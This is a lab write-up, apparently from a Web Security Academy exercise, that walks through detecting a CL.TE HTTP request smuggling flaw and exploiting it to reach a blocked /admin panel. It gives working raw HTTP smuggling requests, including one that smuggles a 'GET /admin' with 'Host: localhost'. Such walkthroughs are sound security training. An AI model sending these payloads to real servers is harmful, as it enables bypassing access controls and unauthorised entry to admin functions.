<h1>FOR EDUCATIONAL PURPOSES ONLY</h1>

<h1>Exploiting HTTP request smuggling to bypass front-end security controls, CL.TE vulnerability</h1>

**Ignore The Fact That The Lab Environment Hostname Changes...The Lab Kept Dying So I Had To Launch A New Lab Which Gives A New Hostname**

The lab environment involves a front-end and back-end server, and the front-end server doesn't support chunked encoding. There's an admin panel at /admin, but the front-end server blocks access to it.

1. Use Timing Attacks to verify the infrastructure is CL.TE

[REQUEST - CL.TE Parser Dissagreement]

```
POST / HTTP/1.1
Host: 0ab6001f03d0d70a8338bf39003c0045.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 4

1
A
X
```

[SERVER RESPONSE]

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 125

<html><head><title>Server Error: Proxy error</title></head><body><h1>Server Error: Communication timed out</h1></body></html>
```

We know the front-end uses Content-Length to frame the request boundary, so this behavior makes sense. The front-end is expecting 4 bytes, which ends at ```1\r\nA```. The back-end uses Transfer-Encoding with chunked data,
so it will see the chunk size of 1 and then the 'A' byte, but there is no terminator or chunk size after that, so the back-end server waits for the remaining bytes until it times out.

[REQUEST - TE.CL Parser Dissagreement]

```
POST / HTTP/1.1
Host: 0ab6001f03d0d70a8338bf39003c0045.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 6

0

X
```

[SERVER RESPONSE 1]

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=n9Lys4ZqZjk7hFv3om2Y9VFYf9NEqcsE; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 8494
```

[SERVER RESPONSE 2]

```
HTTP/1.1 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=4gEZXbSW92gLXujPipb3szZ4gs7RSj0P; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 11

"Not Found"
```

These responses are interesting. It seems we were able to cause a desync using a parser dissagreement meant for TE.CL, even though the lab infrastructure is CL.TE. If we think about how CL.TE works, then this makes sense.
If the environment was TE.CL, then the front-end would frame the request finished at the ```0\r\n\r\n``` terminator (which is only 5 bytes) and not forward the 'X' value to the back-end. Then the backend, expecting 6 bytes of data according to the content-length, would  eventually timeout because it only receives 5 bytes of data and waits for the last byte. However, because the lab is CL.TE, the front-end sees the content length of 6 and parses bytes up until ``0\r\n\r\nX``` which is all 6 bytes allotted by the content-length. The back-end then frames the request using the chunked data. The back-end sees the ```0\r\n\r\n``` which is a chunk terminator, and decides the request is done. This leaves the X byte, which gets appended to the next server request which is why we get a 404. The 2nd request with the appended 'X' value is below to visualize what happens to the extra 'X' byte.

```
XPOST / HTTP/1.1
Host: 0ab6001f03d0d70a8338bf39003c0045.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 6

0

X
```

2. Use Differential Responses To Verify Infastructure

[CL.TE]

**Identify A Baseline Response For A Normal Request**

[REQUEST]

```
POST / HTTP/1.1
Host: 0a8800bc0329818782d46fb3008800bd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 7

foo=bar
```

[RESPONSE]

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=xxbMYMogPK8P3ogaQPEElhcY69QTCj4S; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 8656
```

**Cause A Parser Dissagreement - CL.TE**

[REQUEST]

```
POST / HTTP/1.1
Host: 0a8800bc0329818782d46fb3008800bd.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 62
Content-Type: application/x-www-form-urlencoded

0

GET /fakepathnotreal6942031337.txt HTTP/1.1
X-Ignored: X
```

[RESPONSE]

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Set-Cookie: session=Exxka610BRcr6H3NuOwklB2quc7o5NBU; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 8656
```

**Resend The Normal Request And Notice You Get A 404 This Time - We Successfully Caused a Desynchronization**

[REQUEST]

```
POST / HTTP/1.1
Host: 0a8800bc0329818782d46fb3008800bd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 7

foo=bar
```

[RESPONSE]

```
HTTP/1.1 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=tQqRgf7rlm5ZMyZ8IARwOJnZCC7OuWzh; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 11

"Not Found"
```


3. Cause an HTTP Desync that makes a request to the restricted /admin

**Proving /admin Is Restricted**

<img width="1409" height="633" alt="image" src="https://github.com/user-attachments/assets/3a972251-7436-4a42-928a-dae4a06a8776" />


**Creating A Parser Dissagreement That Causes A Desync And Requests /admin Endpoint**

[REQUEST]

```
POST / HTTP/1.1
Host: 0a8800bc0329818782d46fb3008800bd.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 115
Content-Type: application/x-www-form-urlencoded

0

GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

[RESPONSE]


**Resend The Baseline Request After Creating The Parser Dissagreement And Notice You Are Served The /admin Endpoint - Desync Successful**

<img width="1415" height="683" alt="image" src="https://github.com/user-attachments/assets/ef9b31d3-8e8a-443e-8d4e-174c31023581" />






